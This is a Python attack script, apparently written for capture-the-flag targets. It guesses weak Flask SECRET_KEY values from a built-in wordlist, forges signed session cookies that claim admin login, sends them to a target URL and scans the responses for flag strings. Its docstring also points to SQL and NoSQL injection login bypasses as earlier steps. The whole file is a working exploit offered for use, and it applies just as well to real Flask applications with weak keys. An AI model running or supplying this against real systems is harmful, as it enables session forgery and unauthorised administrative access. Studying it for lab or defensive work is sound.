#!/usr/bin/env python3
"""Forge a Flask session cookie from a weak SECRET_KEY and prove it.

Use this only after input-based login bypasses (SQL/NoSQL injection, auth
bypass payloads, etc.) have been tested and failed.  A /login that returns 500
for normal credentials is NOT proof that the login is broken or that
SECRET_KEY guessing is the only path; try login_sqli_probe.py first.

Compatibility notes (learned the hard way):
  * Flask's SecureCookieSessionInterface uses signer_kwargs
    {'key_derivation': 'hmac', 'digest_method': sha1} -> key = HMAC(secret, salt).
  * itsdangerous encodes the timestamp as base64(int.to_bytes(ts, 'big')), not
    as a decimal string.
  * Flask >= 2.3 base64-encodes the JSON as-is; older Flask zlib-compresses it.

Usage:
    flask_forge.py --base http://target:80 --check /admin/flag \
        [--payload '{"logged_in":true,"user":"admin"}'] [--wordlist file]
        [--cookie-name session] [--timeout 4]
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import re
import sys
import time
import urllib.error
import urllib.request
import zlib

DEFAULT_SECRETS = """
secret Secret SECRET secret_key secretkey secret-key super-secret
super-secret-key supersecret dev development changeme change-me change_me
password passw0rd admin administrator flask flask-secret flask_secret
flask-secret-key key keyboard-cat s3cr3t s3cret mysecret my-secret-key
app app-secret application django-insecure test testing todo fixme default
please-change-me 123456 qwerty
""".split()

FLAG_RE = re.compile(rb"[A-Za-z0-9_]{2,24}\{[ -~]{3,90}?\}")


def b64u(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def b64_int(n: int) -> bytes:
    if n <= 0:
        raw = bytes([0])
    else:
        raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return b64u(raw)


def sign(value: bytes, secret: str, salt: str = "cookie-session",
         digest=hashlib.sha1, derivation: str = "hmac") -> bytes:
    if derivation == "hmac":
        derived = hmac.new(secret.encode(), salt.encode(), digest).digest()
    else:  # django-concat (itsdangerous default)
        derived = digest((salt + "signer" + secret).encode()).digest()
    return b64u(hmac.new(derived, value, digest).digest())


def make_cookie(payload: dict, secret: str, salt: str = "cookie-session",
                compress: bool = False, derivation: str = "hmac") -> str:
    raw = json.dumps(payload, separators=(",", ":")).encode()
    body = b64u(zlib.compress(raw) if compress else raw)
    value = body + b"." + b64_int(int(time.time()))
    return (value + b"." + sign(value, secret, salt, derivation=derivation)).decode()


def fetch(url: str, cookie: str, name: str, timeout: float):
    req = urllib.request.Request(url)
    req.add_header("Cookie", "%s=%s" % (name, cookie))
    req.add_header("User-Agent", "Mozilla/5.0 Chrome/120")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read(4000)
    except urllib.error.HTTPError as e:
        return e.code, e.read(2000)
    except Exception as exc:
        return 0, str(exc).encode()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--check", default="/admin/flag")
    ap.add_argument("--payload",
                    default='{"logged_in":true,"user":"admin","username":"admin","admin":true}')
    ap.add_argument("--wordlist")
    ap.add_argument("--cookie-name", default="session")
    ap.add_argument("--timeout", type=float, default=4)
    a = ap.parse_args()

    secrets = list(DEFAULT_SECRETS)
    if a.wordlist:
        with open(a.wordlist, encoding="utf-8", errors="replace") as fh:
            secrets += [l.strip() for l in fh if l.strip()]
    payload = json.loads(a.payload)
    url = a.base.rstrip("/") + a.check

    base_status, base_body = fetch(url, "x", a.cookie_name, a.timeout)
    print("[flask_forge] baseline %s -> HTTP %s (%d B)" % (url, base_status, len(base_body)), flush=True)

    modes = ((False, "hmac"), (True, "hmac"), (False, "django-concat"))
    for secret in secrets:
        for compress, derivation in modes:
            cookie = make_cookie(payload, secret, compress=compress, derivation=derivation)
            status, body = fetch(url, cookie, a.cookie_name, a.timeout)
            flag = FLAG_RE.search(body or b"")
            if flag:
                print("[HIT] secret=%r mode=%s/%s" % (secret, compress, derivation))
                print("[FLAG] %s" % flag.group(0).decode("latin1"))
                return 0
            if status != base_status and status in (200, 204, 302) and body != base_body:
                print("[HIT?] secret=%r mode=%s/%s -> HTTP %s body=%r" %
                      (secret, compress, derivation, status, (body or b"")[:160]))
    print("[flask_forge] no key hit (%d tried)" % len(secrets))
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
